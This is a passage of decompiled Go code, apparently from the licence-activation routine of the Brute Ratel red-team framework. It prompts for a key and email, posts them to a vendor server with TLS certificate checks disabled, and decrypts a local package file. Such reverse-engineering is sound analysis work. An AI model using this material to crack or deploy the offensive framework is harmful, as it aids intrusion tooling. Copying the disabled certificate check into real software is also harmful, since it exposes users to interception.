  __int64 v348; // [rsp+A0h] [rbp-AB0h]
  unsigned __int64 v349; // [rsp+A8h] [rbp-AA8h]
  __int64 v350; // [rsp+B0h] [rbp-AA0h]
  __int64 v351; // [rsp+B8h] [rbp-A98h]
  unsigned __int64 v352; // [rsp+C0h] [rbp-A90h]
  unsigned __int64 v353; // [rsp+C8h] [rbp-A88h]
  __int64 v354; // [rsp+D0h] [rbp-A80h]
  unsigned __int64 v355; // [rsp+D8h] [rbp-A78h]
  signed __int64 v356; // [rsp+E0h] [rbp-A70h]
  signed __int64 v357; // [rsp+E8h] [rbp-A68h]
  unsigned __int64 v358; // [rsp+F0h] [rbp-A60h]
  unsigned __int64 v359; // [rsp+F8h] [rbp-A58h]
  __int64 v360; // [rsp+100h] [rbp-A50h]
  __int64 v361; // [rsp+108h] [rbp-A48h]
  __int64 v362; // [rsp+110h] [rbp-A40h]
  __int64 v363; // [rsp+118h] [rbp-A38h]
  __int64 v364; // [rsp+120h] [rbp-A30h]
  __int64 v365; // [rsp+128h] [rbp-A28h]
  __int64 v366; // [rsp+130h] [rbp-A20h]
  __int64 v367; // [rsp+138h] [rbp-A18h]
  unsigned __int64 v368; // [rsp+140h] [rbp-A10h]
  unsigned __int64 v369; // [rsp+148h] [rbp-A08h]
  __int64 v370; // [rsp+150h] [rbp-A00h]
  __int64 v371; // [rsp+158h] [rbp-9F8h]
  __int64 v372; // [rsp+160h] [rbp-9F0h]
  __int64 v373; // [rsp+168h] [rbp-9E8h]
  __int64 v374; // [rsp+170h] [rbp-9E0h]
  __int64 v375; // [rsp+178h] [rbp-9D8h]
  __int64 v376; // [rsp+180h] [rbp-9D0h]
  unsigned __int64 v377; // [rsp+188h] [rbp-9C8h]
  __int64 v378; // [rsp+190h] [rbp-9C0h]
  __int64 v379; // [rsp+198h] [rbp-9B8h]
  unsigned __int64 v380; // [rsp+1A0h] [rbp-9B0h]
  unsigned __int64 v381; // [rsp+1A8h] [rbp-9A8h]
  signed __int64 v382; // [rsp+1B0h] [rbp-9A0h]
  signed __int64 v383; // [rsp+1B8h] [rbp-998h]
  unsigned __int64 v384; // [rsp+1C0h] [rbp-990h]
  unsigned __int64 v385; // [rsp+1C8h] [rbp-988h]
  unsigned __int64 v386; // [rsp+1D0h] [rbp-980h]
  _QWORD_x2 UidSum; // [rsp+1D8h] [rbp-978h]
  _QWORD_x2 v388; // [rsp+1E8h] [rbp-968h] BYREF
  char v389[32]; // [rsp+1F8h] [rbp-958h] BYREF
  char v390[32]; // [rsp+218h] [rbp-938h] BYREF
  char v391[32]; // [rsp+238h] [rbp-918h] BYREF
  char v392[32]; // [rsp+258h] [rbp-8F8h] BYREF
  char v393[32]; // [rsp+278h] [rbp-8D8h] BYREF
  char v394[32]; // [rsp+298h] [rbp-8B8h] BYREF
  char v395[32]; // [rsp+2B8h] [rbp-898h] BYREF
  char v396[32]; // [rsp+2D8h] [rbp-878h] BYREF
  char v397[32]; // [rsp+2F8h] [rbp-858h] BYREF
  char v398; // [rsp+318h] [rbp-838h] BYREF
  _QWORD *v399; // [rsp+330h] [rbp-820h]
  char v400; // [rsp+360h] [rbp-7F0h] BYREF
  _QWORD *v401; // [rsp+378h] [rbp-7D8h]
  char v402; // [rsp+3A8h] [rbp-7A8h] BYREF
  _QWORD *v403; // [rsp+3C0h] [rbp-790h]
  char v404; // [rsp+3F0h] [rbp-760h] BYREF
  _QWORD *v405; // [rsp+408h] [rbp-748h]
  __int64 v406; // [rsp+438h] [rbp-718h]
  __int64 v407; // [rsp+440h] [rbp-710h]
  `*os.File` v408; // [rsp+448h] [rbp-708h]
  char *v409; // [rsp+450h] [rbp-700h]
  __int64 v410; // [rsp+458h] [rbp-6F8h]
  uint8 *v411; // [rsp+460h] [rbp-6F0h]
  `net/http.Client` *v412; // [rsp+468h] [rbp-6E8h]
  __int64 v413; // [rsp+470h] [rbp-6E0h]
  __int64 v414; // [rsp+478h] [rbp-6D8h]
  __int64 v415; // [rsp+480h] [rbp-6D0h]
  __int64 v416; // [rsp+488h] [rbp-6C8h]
  __int64 v417; // [rsp+490h] [rbp-6C0h]
  __int64 v418; // [rsp+498h] [rbp-6B8h]
  __int64 v419; // [rsp+4A0h] [rbp-6B0h]
  __int64 v420; // [rsp+4A8h] [rbp-6A8h]
  __int64 v421; // [rsp+4B0h] [rbp-6A0h]
  __int64 v422; // [rsp+4B8h] [rbp-698h]
  __int64 v423; // [rsp+4C0h] [rbp-690h]
  _QWORD *v424; // [rsp+4C8h] [rbp-688h]
  __int64 v425; // [rsp+4D0h] [rbp-680h]
  __int64 v426; // [rsp+4D8h] [rbp-678h]
  __int64 v427; // [rsp+4E0h] [rbp-670h]
  __int64 v428; // [rsp+4E8h] [rbp-668h]
  __int64 v429; // [rsp+4F0h] [rbp-660h]
  char *v430; // [rsp+4F8h] [rbp-658h]
  __int64 v431; // [rsp+500h] [rbp-650h]
  `net/http.Transport` *`p_net/http.Transport`; // [rsp+508h] [rbp-648h]
  __int64 v433; // [rsp+510h] [rbp-640h]
  __int64 v434; // [rsp+518h] [rbp-638h]
  __int64 v435; // [rsp+520h] [rbp-630h]
  `map[string]interface {}` *v436; // [rsp+528h] [rbp-628h]
  `map[string]interface {}` *v437; // [rsp+530h] [rbp-620h]
  `map[string]interface {}` *v438; // [rsp+538h] [rbp-618h]
  `map[string]interface {}` *`p_map[string]interface {}`; // [rsp+540h] [rbp-610h]
  _QWORD v440[2]; // [rsp+548h] [rbp-608h] BYREF
  _QWORD v441[2]; // [rsp+558h] [rbp-5F8h] BYREF
  _QWORD v442[2]; // [rsp+568h] [rbp-5E8h] BYREF
  _QWORD v443[2]; // [rsp+578h] [rbp-5D8h] BYREF
  _QWORD v444[2]; // [rsp+588h] [rbp-5C8h] BYREF
  _QWORD v445[2]; // [rsp+598h] [rbp-5B8h] BYREF
  _QWORD v446[2]; // [rsp+5A8h] [rbp-5A8h] BYREF
  _QWORD v447[2]; // [rsp+5B8h] [rbp-598h] BYREF
  _QWORD v448[2]; // [rsp+5C8h] [rbp-588h] BYREF
  _QWORD v449[2]; // [rsp+5D8h] [rbp-578h] BYREF
  _QWORD v450[2]; // [rsp+5E8h] [rbp-568h] BYREF
  _QWORD v451[2]; // [rsp+5F8h] [rbp-558h] BYREF
  _QWORD v452[2]; // [rsp+608h] [rbp-548h] BYREF
  __int128 v453; // [rsp+618h] [rbp-538h] BYREF
  __int128 v454; // [rsp+628h] [rbp-528h] BYREF
  __int128 v455; // [rsp+638h] [rbp-518h] BYREF
  __int128 v456; // [rsp+648h] [rbp-508h] BYREF
  _QWORD v457[2]; // [rsp+658h] [rbp-4F8h] BYREF
  __int128 v458; // [rsp+668h] [rbp-4E8h] BYREF
  __int128 v459; // [rsp+678h] [rbp-4D8h] BYREF
  __int128 v460; // [rsp+688h] [rbp-4C8h] BYREF
  __int128 v461; // [rsp+698h] [rbp-4B8h] BYREF
  __int128 v462; // [rsp+6A8h] [rbp-4A8h] BYREF
  __int128 v463; // [rsp+6B8h] [rbp-498h] BYREF
  __int128 v464; // [rsp+6C8h] [rbp-488h] BYREF
  __int128 v465; // [rsp+6D8h] [rbp-478h] BYREF
  time.Time v466; // [rsp+6E8h] [rbp-468h]
  _3__QWORDs v467; // [rsp+700h] [rbp-450h]
  _3__QWORDs v468; // [rsp+718h] [rbp-438h]
  signed __int64 v469; // [rsp+730h] [rbp-420h]
  signed __int64 v470; // [rsp+738h] [rbp-418h]
  __int64 v471; // [rsp+740h] [rbp-410h]
  time.Time v472; // [rsp+748h] [rbp-408h]
  _QWORD v473[3]; // [rsp+760h] [rbp-3F0h] BYREF
  _QWORD v474[2]; // [rsp+778h] [rbp-3D8h] BYREF
  __int128 v475; // [rsp+788h] [rbp-3C8h]
  _QWORD v476[2]; // [rsp+798h] [rbp-3B8h] BYREF
  __int128 v477; // [rsp+7A8h] [rbp-3A8h]
  __int128 v478; // [rsp+7B8h] [rbp-398h] BYREF
  __int128 v479; // [rsp+7C8h] [rbp-388h]
  __int128 v480; // [rsp+7D8h] [rbp-378h] BYREF
  __int128 v481; // [rsp+7E8h] [rbp-368h]
  __int128 v482; // [rsp+7F8h] [rbp-358h] BYREF
  __int128 v483; // [rsp+808h] [rbp-348h]
  __int128 v484; // [rsp+818h] [rbp-338h]
  __int64 v485; // [rsp+828h] [rbp-328h]
  _QWORD v486[10]; // [rsp+830h] [rbp-320h] BYREF
  _QWORD v487[11]; // [rsp+880h] [rbp-2D0h] BYREF
  string v488[39]; // [rsp+8D8h] [rbp-278h] BYREF
  `crypto/tls.Config` *`p_crypto/tls.Config`; // 0:rax.8
  `net/http.Client` *`p_net/http.Client`; // 0:rax.8
  bytes.Buffer *p_bytes.Buffer; // 0:rax.8
  string v492; // 0:rdi.16
  string v493; // 0:rdi.16
  _2__QWORDs v494; // 0:kr20_16.16
  _2__QWORDs v495; // 0:kr30_16.16
  _2__QWORDs v496; // 0:kr60_16.16
  _2__QWORDs v497; // 0:kr70_16.16
  _2__QWORDs v498; // 0:krA0_16.16
  __QWORD__BYTE v499; // 0:krB0_16.16
  _2__QWORDs v500; // 0:krE0_16.16
  __QWORD__BYTE v501; // 0:krF0_16.16
  _2__QWORDs v502; // 0:kr100_16.16
  _2__QWORDs v503; // 0:kr110_16.16
  _2__QWORDs v504; // 0:kr150_16.16
  _2__QWORDs v505; // 0:kr180_16.16
  _2__QWORDs v506; // 0:kr190_16.16
  _2__QWORDs v507; // 0:kr1C0_16.16
  string v508; // 0:kr1D0_16.16
  _2__QWORDs v509; // 0:kr220_16.16
  _2__QWORDs v510; // 0:kr230_16.16
  _2__QWORDs v511; // 0:kr240_16.16
  _2__QWORDs v512; // 0:kr250_16.16
  _2__QWORDs v513; // 0:kr260_16.16
  _2__QWORDs v514; // 0:kr270_16.16
  _2__QWORDs v515; // 0:kr280_16.16
  _2__QWORDs v516; // 0:kr290_16.16
  _2__QWORDs v517; // 0:kr2A0_16.16
  _2__QWORDs v518; // 0:kr2B0_16.16
  _2__QWORDs v519; // 0:kr300_16.16
  _2__QWORDs v520; // 0:kr310_16.16
  _2__QWORDs v521; // 0:kr320_16.16
  _2__QWORDs v522; // 0:kr330_16.16
  _2__QWORDs v523; // 0:kr3D0_16.16
  _2__QWORDs v524; // 0:kr3E0_16.16
  _2__QWORDs v525; // 0:kr3F0_16.16
  _2__QWORDs v526; // 0:kr420_16.16
  _2__QWORDs v527; // 0:kr430_16.16
  _2__QWORDs v528; // 0:kr440_16.16
  _2__QWORDs v529; // 0:kr450_16.16
  _2__QWORDs v530; // 0:kr480_16.16
  _2__QWORDs v531; // 0:kr490_16.16
  string v532; // 0:kr4C0_16.16
  _2__QWORDs v533; // 0:kr4D0_16.16
  _2__QWORDs v534; // 0:kr4E0_16.16
  _2__QWORDs v535; // 0:kr4F0_16.16
  _2__QWORDs v536; // 0:kr500_16.16
  _2__QWORDs v537; // 0:kr510_16.16
  error v538; // 0:kr528_16.16
  _2__QWORDs v539; // 0:kr5E0_16.16
  _2__QWORDs v540; // 0:kr5F0_16.16
  _2__QWORDs v541; // 0:kr600_16.16
  _2__QWORDs v542; // 0:kr610_16.16
  _2__QWORDs v543; // 0:kr620_16.16
  _2__QWORDs v544; // 0:kr630_16.16
  _2__QWORDs v545; // 0:kr640_16.16
  _2__QWORDs v546; // 0:kr650_16.16
  _2__QWORDs v547; // 0:kr660_16.16
  _2__QWORDs v548; // 0:kr670_16.16
  _2__QWORDs v549; // 0:kr680_16.16
  _2__QWORDs v550; // 0:kr690_16.16
  _3__QWORDs v551; // 0:kr40_24.24
  _3__QWORDs v552; // 0:kr160_24.24
  _3__QWORDs v553; // 0:kr1E0_24.24
  time.Time v554; // 0:kr208_24.24
  _3__QWORDs v555; // 0:kr2E0_24.24
  _3__QWORDs v556; // 0:kr340_24.24
  _3__QWORDs v557; // 0:kr368_24.24
  time.Time v558; // 0:kr4A0_24.24
  _3__QWORDs v559; // 0:kr548_24.24
  _3__QWORDs v560; // 0:kr560_24.24
  _3__QWORDs v561; // 0:kr588_24.24
  _3__QWORDs v562; // 0:kr5A0_24.24
  _3__QWORDs v563; // 0:kr5C8_24.24
  _4__QWORDs v564; // 0:kr00_32.32
  _4__QWORDs All; // 0:kr80_32.32
  _4__QWORDs v566; // 0:krC0_32.32
  _4__QWORDs v567; // 0:kr1A0_32.32
  _4__QWORDs v568; // 0:kr2C0_32.32
  _4__QWORDs v569; // 0:kr380_32.32
  _4__QWORDs v570; // 0:kr400_32.32
  _4__QWORDs v571; // 0:kr460_32.32
  _5__QWORDs File; // 0:kr120_40.40
  _2__DWORDs__QWORD_6__DWORDs v573; // 0:kr3A0_40.40
  time.Time v574; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v575; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v576; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v346 <= *(_QWORD *)(v9 + 16) )
    v0 = runtime.morestack_noctxt(v0);
  v388 = 0;
  UidSum = main.getUidSum(v0, v2, v1, v3, v4, v5, v6, v7, v8);
  v388 = UidSum;
  v323 = 0;
  v564 = os.Stat("xmodlib.bin", 11);
  v297 = v564._2;
  v298 = v564._3;
  if ( v564._2 == 0 )
    goto LABEL_61;
  v435 = qword_B59348;
  memset(v487, 0, sizeof(v487));
  v11 = runtime.makeslice(&RTYPE_uint8, 4096, 4096);
  memset(v486, 0, sizeof(v486));
  v485 = v11;
  v486[0] = 4096;
  v486[1] = 4096;
  v486[2] = `go.itab.*os.File,*io.Reader`;
  v486[3] = v435;
  v486[8] = -1;
  v486[9] = -1;
  v487[0] = v11;
  qmemcpy(&v487[1], v486, 80);
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, "[!] Enter activation key: ", 26, 0, 0, 0);
  v559 = `bufio.(*Reader).ReadString`(v487, 10);
  v374 = v559._1;
  v425 = v559._0;
  if ( v559._2 != 0 )
  {
    v12 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v464 = 0;
    v494 = runtime.slicebytetostring(0, v12, v13);
    v14 = runtime.convTstring(v494._0, v494._1);
    *(_QWORD *)&v464 = &RTYPE_string;
    *((_QWORD *)&v464 + 1) = v14;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v464, 1, 1);
    os.Exit(0);
  }
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, "[!] Enter registered email ID: ", 31, 0, 0, 0);
  v560 = `bufio.(*Reader).ReadString`(v487, 10);
  v320 = v560._0;
  v321 = v560._1;
  v354 = v560._1;
  v410 = v560._0;
  if ( v560._2 != 0 )
  {
    v15 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v463 = 0;
    v495 = runtime.slicebytetostring(0, v15, v16);
    v17 = runtime.convTstring(v495._0, v495._1);
    *(_QWORD *)&v463 = &RTYPE_string;
    *((_QWORD *)&v463 + 1) = v17;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v463, 1, 1);
    os.Exit(0);
    v320 = v410;
    v321 = v354;
  }
  if ( v321 != 0 )
  {
    v19 = runtime.memequal(v320 + v321 - 1, unk_90EFF0, 1);
    v321 = v354;
    v18 = v19;
    v320 = v410;
  }
  else
  {
    v18 = 0;
  }
  if ( v18 != 0 )
  {
    v20 = v321 - 1;
    if ( v321 == 0 )
      runtime.panicSliceAlen(v320, 0, v20);
  }
  else
  {
    v20 = v321;
  }
  v346 = v20;
  v21 = v374;
  if ( v374 != 0 )
  {
    v23 = runtime.memequal(v374 + v425 - 1, unk_90EFF0, 1);
    v20 = v346;
    v21 = v374;
    v321 = v354;
    v22 = v23;
    v320 = v410;
  }
  else
  {
    v22 = 0;
  }
  if ( v22 != 0 )
  {
    v24 = v21 - 1;
    if ( v21 == 0 )
      runtime.panicSliceAlen(v320, v321, -1);
  }
  else
  {
    v24 = v21;
  }
  v561 = main.main.func1(v425, v24, v320, v20);
  v415 = v561._0;
  v360 = v561._1;
  v361 = v561._2;
  `p_map[string]interface {}` = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
  v434 = runtime.makemap_small(`p_map[string]interface {}`);
  v433 = runtime.convTslice(v415, v360, v361);
  v25 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v434, v410, v346);
  *v25 = &`RTYPE_[]uint8`;
  if ( dword_B89DB0 != 0 )
  {
    v27 = runtime.gcWriteBarrier2();
    v26 = v433;
    *v27 = (void *)v433;
    v27[1] = (void *)v25[1];
  }
  else
  {
    v26 = v433;
  }
  v25[1] = v26;
  v433 = runtime.convTstring(sRetrace212.str, sRetrace212.len);
  v28 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v434, "version", 7);
  *v28 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v32 = runtime.gcWriteBarrier4();
    v29 = v433;
    *v32 = (void *)v433;
    v32[1] = (void *)v28[1];
    v31 = (void *)v434;
    v32[2] = (void *)v434;
    v30 = `p_map[string]interface {}`;
    v32[3] = *`p_map[string]interface {}`;
  }
  else
  {
    v29 = v433;
    v30 = `p_map[string]interface {}`;
    v31 = (void *)v434;
  }
  v28[1] = v29;
  *v30 = v31;
  v551 = `encoding/json.Marshal`(&`RTYPE_*map[string]interface {}`, v30);
  v411 = (uint8 *)v551._0;
  v356 = v551._1;
  v357 = v551._2;
  `p_net/http.Transport` = (`net/http.Transport` *)runtime.newobject(&`RTYPE_net/http.Transport`);
  `p_crypto/tls.Config` = (`crypto/tls.Config` *)runtime.newobject(&`RTYPE_crypto/tls.Config`);
  `p_crypto/tls.Config`->InsecureSkipVerify = true;
  if ( dword_B89DB0 != 0 )
  {
    v34 = runtime.gcWriteBarrier2();
    *v34 = `p_crypto/tls.Config`;
    v33 = `p_net/http.Transport`;
    v34[1] = `p_net/http.Transport`->TLSClientConfig;
  }
  else
  {
    v33 = `p_net/http.Transport`;
  }
  v33->TLSClientConfig = `p_crypto/tls.Config`;
  `p_net/http.Client` = (`net/http.Client` *)runtime.newobject(&`RTYPE_net/http.Client`);
  `p_net/http.Client`->Transport.tab = `go.itab.*http.Transport,*http.RoundTripper`;
  if ( dword_B89DB0 != 0 )
  {
    v36 = runtime.gcWriteBarrier1();
    v35 = `p_net/http.Transport`;
    *v36 = `p_net/http.Transport`;
  }
  else
  {
    v35 = `p_net/http.Transport`;
  }
  v412 = `p_net/http.Client`;
  `p_net/http.Client`->Transport.data = v35;
  p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
  p_bytes.Buffer->buf.len = v356;
  p_bytes.Buffer->buf.cap = v357;
  if ( dword_B89DB0 != 0 )
  {
    v38 = runtime.gcWriteBarrier1();
    v37 = v411;
    *v38 = v411;
  }
  else
  {
    v37 = v411;
  }
  p_bytes.Buffer->buf.array = v37;
  v496 = `net/http.(*Client).Post`(
           v412,
           sHttpsBruterate.str,
           sHttpsBruterate.len,
           "application/json",
           16,
           `go.itab.*bytes.Buffer,*io.Reader`,
           p_bytes.Buffer);
  v299 = v496._0;
  v427 = v496._0;
  if ( v496._1 != 0 )
  {
    v45 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v462 = 0;
    v497 = runtime.slicebytetostring(0, v45, v46);
    v47 = runtime.convTstring(v497._0, v497._1);
    *(_QWORD *)&v462 = &RTYPE_string;
    *((_QWORD *)&v462 + 1) = v47;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v462, 1, 1);
    os.Exit(0);
    v299 = v427;
  }
  v48 = *(_QWORD *)(v299 + 64);
  v49 = *(_QWORD *)(v299 + 72);
  v473[0] = main.main.func8;
  v473[1] = v48;
  v473[2] = v49;
  v405 = v473;
  v50 = runtime.deferprocStack(
          (unsigned int)&v404,
          (unsigned int)main.main.func8,
          (unsigned int)v473,
          v39,
          v40,
          v41,
          v42,
          v43,
          v44);
  if ( v50 != 0 )
  {
    runtime.deferreturn(v50, v52, v51, v53, v54, v55, v56, v57, v58);
    return;
  }
  v59 = *(_QWORD *)(v427 + 64);
  v431 = *(_QWORD *)(v427 + 72);
  v60 = runtime.convI2I(&RTYPE_io.Reader, v59);
  All = io.ReadAll(v60, v431);
  v426 = All._0;
  v375 = All._1;
  v376 = All._2;
  if ( All._3 != 0 )
  {
    v61 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v461 = 0;
    v498 = runtime.slicebytetostring(0, v61, v62);
    v63 = runtime.convTstring(v498._0, v498._1);
    *(_QWORD *)&v461 = &RTYPE_string;
    *((_QWORD *)&v461 + 1) = v63;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v461, 1, 1);
    os.Exit(0);
  }
  v436 = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
  v64 = runtime.makemap_small(v436);
  if ( dword_B89DB0 != 0 )
  {
    v66 = runtime.gcWriteBarrier2();
    *v66 = (void *)v64;
    v65 = v436;
    v66[1] = *v436;
  }
  else
  {
    v65 = v436;
  }
  *v65 = (`map[string]interface {}`)v64;
  if ( `encoding/json.Unmarshal`(v426, v375, v376, &`RTYPE_*map[string]interface {}`) != 0 )
    os.Exit(0);
  v499 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *v436, v410, v346);
  if ( v499._1 == 0 )
  {
    v74 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v459 = 0;
    v502 = runtime.slicebytetostring(0, v74, v75);
    v76 = runtime.convTstring(v502._0, v502._1);
    *(_QWORD *)&v459 = &RTYPE_string;
    *((_QWORD *)&v459 + 1) = v76;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v459, 1, 1);
    os.Exit(0);
    goto LABEL_58;
  }
  if ( *(RTYPE **)v499._0 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v499._0, &RTYPE_string, &`RTYPE_interface {}`);
  v566 = `encoding/base64.(*Encoding).DecodeString`(
           qword_B59300,
           **(_QWORD **)(v499._0 + 8LL),
           *(_QWORD *)(*(_QWORD *)(v499._0 + 8LL) + 8LL));
  if ( v566._3 == 0 )
  {
    v419 = v566._0;
    v365 = v566._1;
    v366 = v566._2;
    v501 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *v436, "version", 7);
    if ( v501._1 != 0 )
    {
      if ( *(RTYPE **)v501._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v501._0, &RTYPE_string, &`RTYPE_interface {}`);
      v70 = *(_QWORD **)(v501._0 + 8LL);
      v71 = v70[1];
      if ( sRetrace212.len != v71 )
        goto LABEL_55;
      v424 = *(_QWORD **)(v501._0 + 8LL);
      if ( (unsigned __int8)runtime.memequal(*v70, sRetrace212.str, v71) == 0 )
      {
        v70 = v424;
LABEL_55:
        v431 = *v70;
        v386 = v70[1];
        v478 = 0;
        v479 = 0;
        v72 = runtime.convTstring(sRetrace212.str, sRetrace212.len);
        *(_QWORD *)&v478 = &RTYPE_string;
        *((_QWORD *)&v478 + 1) = v72;
        v73 = runtime.convTstring(v431, v386);
        *(_QWORD *)&v479 = &RTYPE_string;
        *((_QWORD *)&v479 + 1) = v73;
        fmt.Fprintf(
          `go.itab.*os.File,*io.Writer`,
          qword_B59350,
          "[!!!] You are using '%s', but the latest version is '%s'. Please download the new package from https://brutera"
          "tel.com/tabs/download/\n"
          "\n"
          "Crea",
          134,
          &v478,
          2,
          2);
        os.Exit(0);
      }
    }
    main.main.func2((unsigned int)&v388, 16, 16, (unsigned int)&v323, v419, v365, v366, v425, v374, v410, v354);
    goto LABEL_58;
  }
  v67 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
  v460 = 0;
  v500 = runtime.slicebytetostring(0, v67, v68);
  v69 = runtime.convTstring(v500._0, v500._1);
  *(_QWORD *)&v460 = &RTYPE_string;
  *((_QWORD *)&v460 + 1) = v69;
  fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v460, 1, 1);
  os.Exit(0);
LABEL_58:
  if ( v323 == 0 )
  {
    v77 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v458 = 0;
    v503 = runtime.slicebytetostring(0, v77, v78);
    v79 = runtime.convTstring(v503._0, v503._1);
    *(_QWORD *)&v458 = &RTYPE_string;
    *((_QWORD *)&v458 + 1) = v79;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v458, 1, 1);
    os.Exit(0);
  }
  v457[0] = &RTYPE_string;
  v457[1] = &sLicenseActivat;
  fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v457, 1, 1);
  os.Exit(0);
LABEL_61:
  File = os.ReadFile("xmodlib.bin", 11, v297, v298, v10);
  v300 = File._2;
  if ( File._3 != 0 )
  {
    v420 = File._0;
    v369 = File._2;
    v368 = File._1;
    os.Exit(0);
    v300 = v369;
  }
  v81 = main.main.func3(&v388, 16, v80, v300, 16);
  v84 = qword_B228C8
      + qword_B228C0
      + qword_B228B8
      + qword_B228B0
      + qword_B228A8
      + qword_B228A0
      + qword_B22898
      + qword_B22890
      + qword_B22888
      + qword_B22880
      + qword_B22878
      + qword_B22870
      + qword_B22868
      + qword_B22860
      + qword_B22858
      + qword_B22850
      + qword_B22848
      + qword_B22840
      + qword_B22838
      + qword_B22830
      + qword_B22828
      + qword_B22820
      + qword_B22818
      + qword_B22810
      + qword_B22808
      + qword_B22800
      + qword_B227F8
      + qword_B227F0
      + qword_B227E8
      + qword_B227E0
      + qword_B227D8
      + qword_B227D0
      + qword_B227C8
      + qword_B227C0
      + qword_B227B8
      + qword_B227B0
      + qword_B227A8
      + qword_B227A0;
  v85 = v84 + 16;
  v86 = v83 < v84 + 16;
  if ( (__int64)v83 < v84 + 16 )
  {
    v349 = v84 + 16;
    v368 = v83;
    v420 = v81;
    v369 = v82;
    v386 = qword_B228C8
         + qword_B228C0
         + qword_B228B8
         + qword_B228B0
         + qword_B228A8
         + qword_B228A0
         + qword_B22898
         + qword_B22890
         + qword_B22888
         + qword_B22880
         + qword_B22878
         + qword_B22870
         + qword_B22868
         + qword_B22860
         + qword_B22858
         + qword_B22850
         + qword_B22848
         + qword_B22840
         + qword_B22838
         + qword_B22830
         + qword_B22828
         + qword_B22820
         + qword_B22818
         + qword_B22810
         + qword_B22808
         + qword_B22800
         + qword_B227F8
         + qword_B227F0
         + qword_B227E8
         + qword_B227E0
         + qword_B227D8
         + qword_B227D0
         + qword_B227C8
         + qword_B227C0
         + qword_B227B8
         + qword_B227B0
         + qword_B227A8
         + qword_B227A0;
    main.throwPackageError(v81);
    v86 = v368 < v349;
    v84 = v386;
    v83 = v368;
    v85 = v349;
    v81 = v420;
    v82 = v369;
  }
  if ( v86 )
    runtime.panicSliceB(v85, v83);
  v87 = v83 - v84;
  v88 = v82 - v84;
  v89 = v88 - 16;
  v90 = ((__int64)(16 - v88) >> 63) & v85;
  v91 = v81 + v90;
  if ( v87 == 16 )
  {
    v386 = v88 - 16;
    v430 = (char *)(v81 + v90);
    v385 = 16;
    v384 = v88;
    main.throwPackageError(v81);
    v88 = v384;
    v91 = (__int64)v430;
    v87 = v385;
    v89 = v386;
  }
  v92 = ((_DWORD)v87 - 16) & 0xF;
  if ( (((_DWORD)v87 - 16) & 0xF) != 0 )
  {
    v93 = v88 - v92;
    v94 = v93 - 16;
    v91 += (unsigned __int8)((16 - v93) >> 63) & (unsigned __int8)(v87 - 16) & 0xF;
    v95 = v87 - v92 - 16;
  }
  else
  {
    v95 = v87 - 16;
    v94 = v89;
  }
  v368 = v95;
  v420 = v91;
  v369 = v94;
  v504 = runtime.slicebytetostring(v397, off_B4FA90, qword_B4FA98);
  v562 = main.main.func4(v420, v368, v369, v504._0, v504._1);
  v420 = v562._0;
  v368 = v562._1;
  v369 = v562._2;
  v343 = 58;
  v97 = bytes.Index(&v343, 1, v96, v562._2, 1);
  if ( v369 < v97 )
    runtime.panicSliceAcap(v97, v98, v97);
  v355 = v97;
  v342 = 58;
  v99 = bytes.Index(&v342, 1, v369, v369, 1);
  if ( v368 < v99 + 1 )
    runtime.panicSliceB(v99 + 1, v100);
  v552 = bytes.Trim(
           v420 + (((__int64)(1 - (v369 - v99)) >> 63) & (unsigned __int64)(v99 + 1)),
           v368 - v99 - 1,
           v369 - v99 - 1,
           &unk_910A88,
           1);
  v505 = runtime.slicebytetostring(v396, v552._0, v552._1);
  v567 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v505._0, v505._1);
  v416 = v567._0;
  v362 = v567._1;
  v363 = v567._2;
  if ( v567._3 != 0 )
    main.throwPackageError(v567._0);
  v506 = runtime.slicebytetostring(v395, v420, v355);
  v563 = main.main.func5(v416, v362, v363, v506._0, v506._1);
  v428 = v563._0;
  v377 = v563._1;
  v378 = v563._2;
  v341 = 58;
  v102 = bytes.Index(&v341, 1, v101, v563._2, 1);
  if ( v377 < v102 + 1 )
    runtime.panicSliceB(v102 + 1, v103);
  v340 = 58;
  v359 = v378 - v102 - 1;
  v386 = ((1 - (v378 - v102)) >> 63) & (v102 + 1);
  v104 = bytes.Index(&v340, 1, v386, v378, 1);
  if ( v104 > v359 )
    runtime.panicSliceAcap(v104, v428, v104);
  v413 = v428 + v386;
  v358 = v104;
  v507 = runtime.slicebytetostring(0, v428, v377);
  v553 = strings.genSplit(v507._0, v507._1, &unk_90EFD8, 1, 0, -1);
  v406 = v553._0;
  v345 = v553._1;
  v554 = (time.Time)time.Now(v553._0);
  v472 = v554;
  if ( (v554.wall & 0x8000000000000000LL) != 0LL )
  {
